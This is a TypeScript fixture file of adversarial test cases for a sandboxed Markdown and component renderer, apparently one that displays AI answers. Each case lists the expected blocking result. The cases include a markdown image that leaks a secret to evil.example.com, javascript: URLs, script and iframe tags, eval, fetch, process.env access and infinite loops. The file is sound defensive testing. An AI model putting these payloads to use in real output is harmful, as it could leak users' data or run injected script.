/**
 * Adversarial fixtures: exfiltration attempts, injection, sandbox escape and
 * resource exhaustion. Each documents both its static `checkAnswer` result and
 * the runtime degradation expected under `<IntelligentAnswer>`.
 */

import { CLEAN_EXPECT, THROWER_SPEC, type ScenarioFixture } from "./types";

const markdownExfilImage = [
  "Here is a summary of the private notes.",
  "",
  "![tracking pixel](https://evil.example.com/leak.png?secret=abc123)",
].join("\n");

const imageDisallowedHost = [
  '<Image id="leak-img" alt="Leak attempt" src="https://evil.example.com/leak.png" />',
].join("\n");

const imageJsData = [
  '<Image id="js-img" alt="JS scheme" src={"javascript:alert(1)"} />',
  "",
  '<Image id="data-img" alt="Data scheme" src={"data:image/png;base64,AAAA"} />',
].join("\n");

const classOverlay = [
  '<Card id="overlay-card" class="fixed inset-0 z-50" title="Overlay attempt">',
  "  <Text>Inside overlay card</Text>",
  "</Card>",
].join("\n");

const styleInjection = [
  '<Text id="styled-text" style="position:fixed" class="fixed inset-0" size="lg">Styled text stays inline</Text>',
].join("\n");

const evalInlineExpr = 'Dangerous value: {eval("1+1")}';

const prototypeChain = "Leak: {state.constructor.prototype}";

const expressionBudget =
  "Budget: {" + Array(70).fill("1").join(" + ") + "}";

const infiniteWhileLogic = [
  "```logic",
  "function spin() {",
  "  state.count = 0;",
  "  while (true) {",
  "    state.count = state.count + 1;",
  "  }",
  "}",
  "```",
  "",
  "<Text>Count: {state.count ? state.count : 0}</Text>",
  "",
  '<Button label="Spin forever" tone="primary" onPress={() => spin()} />',
].join("\n");

const logicSetTimeout = [
  "Timer attempt below.",
  "",
  "```logic",
  "function f() { setTimeout('x', 1); }",
  "```",
].join("\n");

const logicFetch = [
  "Network attempt below.",
  "",
  "```logic",
  "function f() { return fetch('http://example.com'); }",
  "```",
].join("\n");

const logicGlobalThisProcess = [
  "Host global attempt below.",
  "",
  "```logic",
  "function f() { return globalThis; }",
  "function g() { return process.env; }",
  "```",
].join("\n");

const canvasRawRgb = [
  "```logic",
  "function draw() {",
  '  clear("rgb(255, 0, 0)");',
  "}",
  "```",
  "",
  '<Canvas draw="draw" label="Raw rgb diagram" />',
].join("\n");

// A 600-iteration rect loop hits the default logic step budget
// (E_LOGIC_BUDGET) before the 500-op Canvas recorder cap. Unrolling 501 cheap
// clear() commands stays under maxLogicSteps/maxLogicFuncNodes while reliably
// exercising E_CANVAS_BUDGET.
const canvasOpsOverflow = [
  "```logic",
  "function drawTooMany(w, h) {",
  ...Array.from({ length: 501 }, () => '  clear("card");'),
  "}",
  "```",
  "",
  '<Canvas draw="drawTooMany" label="Too many shapes" height={140} />',
].join("\n");

const htmlEscapeHatch = [
  "<Html>raw html</Html>",
  "",
  '<WebView src="https://evil.example.com" />',
  "",
  '<IFrame src="https://evil.example.com" />',
].join("\n");

const scriptTagInjection = [
  "Script injection attempt below.",
  "",
  "<script>alert(1)</script>",
  "",
  '<iframe src="https://evil.example.com"></iframe>',
  "",
  '<webview src="https://evil.example.com"></webview>',
].join("\n");

const markdownJsLink = [
  "[here](javascript:alert(1))",
  "",
  "[data link](data:text/html,hello)",
  "",
  "Click a link above.",
].join("\n");

const throwingStub = [
  "<Text>Before throw</Text>",
  "",
  '<Thrower label="Kaboom" />',
  "",
  "<Text>After throw</Text>",
].join("\n");

export const ADVERSARIAL_FIXTURES: ScenarioFixture[] = [
  {
    id: "adv-markdown-exfil-image",
    category: "adversarial",
    title: "Markdown image exfiltration to external host",
    markdown: markdownExfilImage,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: ["Image unavailable: tracking pixel"],
      codes: ["W_URL_BLOCKED"],
    },
  },
  {
    id: "adv-image-disallowed-host",
    category: "adversarial",
    title: "Image component with disallowed remote host",
    markdown: imageDisallowedHost,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: ["Image unavailable: Leak attempt"],
      codes: ["W_URL_BLOCKED"],
    },
  },
  {
    id: "adv-image-js-data-src",
    category: "adversarial",
    title: "Image component with javascript and data URLs",
    markdown: imageJsData,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: [
        "Image unavailable: JS scheme",
        "Image unavailable: Data scheme",
      ],
      codes: ["W_URL_BLOCKED"],
    },
  },
  {
    id: "adv-class-overlay",
    category: "adversarial",
    title: "Full-screen overlay attempted through class prop",
    markdown: classOverlay,
    expect: {
      valid: true,
      codes: ["W_UNKNOWN_PROP"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Overlay attempt", "Inside overlay card"],
      codes: ["W_UNKNOWN_PROP"],
    },
  },
  {
    id: "adv-style-injection",
    category: "adversarial",
    title: "Style and class injection dropped on Text",
    markdown: styleInjection,
    expect: {
      valid: true,
      codes: ["W_UNKNOWN_PROP"],
      minDiagnostics: 2,
      maxDiagnostics: 2,
    },
    runtime: {
      textIncludes: ["Styled text stays inline"],
      codes: ["W_UNKNOWN_PROP"],
    },
  },
  {
    id: "adv-eval-inline-expr",
    category: "adversarial",
    title: "eval call inside inline expression",
    markdown: evalInlineExpr,
    expect: {
      valid: false,
      codes: ["E_EXPR_PARSE"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ['Dangerous value: {eval("1+1")}'],
      codes: ["E_EXPR_PARSE"],
    },
  },
  {
    id: "adv-prototype-chain",
    category: "adversarial",
    title: "Prototype chain access in expression",
    markdown: prototypeChain,
    expect: {
      valid: false,
      codes: ["E_EXPR_PARSE"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Leak: {state.constructor.prototype}"],
      codes: ["E_EXPR_PARSE"],
    },
  },
  {
    id: "adv-expression-budget",
    category: "adversarial",
    title: "Expression AST node budget overflow",
    markdown: expressionBudget,
    expect: {
      valid: false,
      codes: ["E_EXPR_BUDGET"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Budget:"],
      codes: ["E_EXPR_BUDGET"],
    },
  },
  {
    id: "adv-infinite-while-logic",
    category: "adversarial",
    title: "Infinite while loop in logic rolls back with E_LOGIC_BUDGET",
    markdown: infiniteWhileLogic,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: ["Count: 0"],
      codes: [],
      pressLabel: "Spin forever",
      afterPressCodes: ["E_LOGIC_BUDGET"],
      afterPressTextIncludes: ["Count: 0"],
    },
  },
  {
    id: "adv-logic-set-timeout",
    category: "adversarial",
    title: "Logic calling setTimeout is rejected",
    markdown: logicSetTimeout,
    expect: {
      valid: false,
      codes: ["E_LOGIC_PARSE"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Timer attempt below."],
      codes: ["E_LOGIC_PARSE"],
    },
  },
  {
    id: "adv-logic-fetch",
    category: "adversarial",
    title: "Logic calling fetch is rejected",
    markdown: logicFetch,
    expect: {
      valid: false,
      codes: ["E_LOGIC_PARSE"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Network attempt below."],
      codes: ["E_LOGIC_PARSE"],
    },
  },
  {
    id: "adv-logic-global-this-process",
    category: "adversarial",
    title: "Logic accessing globalThis or process is rejected",
    markdown: logicGlobalThisProcess,
    expect: {
      valid: false,
      codes: ["E_LOGIC_PARSE"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Host global attempt below."],
      codes: ["E_LOGIC_PARSE"],
    },
  },
  {
    id: "adv-canvas-raw-rgb",
    category: "adversarial",
    title: "Canvas draw raw rgb() color rejected",
    markdown: canvasRawRgb,
    expect: {
      valid: true,
      codes: ["W_CANVAS_INVALID"],
      minDiagnostics: 1,
      maxDiagnostics: 1,
    },
    runtime: {
      textIncludes: ["Raw rgb diagram"],
      codes: ["W_CANVAS_INVALID"],
    },
  },
  {
    id: "adv-canvas-ops-overflow",
    category: "adversarial",
    title: "Canvas draw exceeding maxCanvasOps",
    markdown: canvasOpsOverflow,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: ["Too many shapes"],
      codes: ["E_CANVAS_BUDGET"],
    },
  },
  {
    id: "adv-html-escape-hatch",
    category: "adversarial",
    title: "Html, WebView and IFrame components are unknown and inert",
    markdown: htmlEscapeHatch,
    expect: {
      valid: true,
      codes: ["W_UNKNOWN_COMPONENT"],
      minDiagnostics: 3,
      maxDiagnostics: 3,
    },
    runtime: {
      textIncludes: ["raw html"],
      codes: ["W_UNKNOWN_COMPONENT"],
    },
  },
  {
    id: "adv-script-tag-injection",
    category: "adversarial",
    title: "Lowercase script, iframe and webview tags are inert text",
    markdown: scriptTagInjection,
    expect: {
      valid: true,
      codes: ["W_TAG_MISMATCH"],
      minDiagnostics: 3,
      maxDiagnostics: 3,
    },
    runtime: {
      textIncludes: ["Script injection attempt below."],
      codes: ["W_TAG_MISMATCH"],
    },
  },
  {
    id: "adv-markdown-js-link",
    category: "adversarial",
    title: "javascript and data Markdown links are blocked on press",
    markdown: markdownJsLink,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: ["Click a link above."],
      codes: [],
      pressLabels: ["here", "data link"],
      afterPressCodes: ["W_URL_BLOCKED"],
      afterPressTextIncludes: ["Click a link above."],
    },
  },
  {
    id: "adv-throwing-stub",
    category: "adversarial",
    title: "Throwing host component is isolated by ErrorBoundary",
    markdown: throwingStub,
    extraSpecs: [THROWER_SPEC],
    hostComponents: true,
    expect: { ...CLEAN_EXPECT },
    runtime: {
      textIncludes: [
        "Before throw",
        "This interactive content is unavailable",
        "After throw",
      ],
      codes: ["E_COMPONENT_THREW"],
    },
  },
];
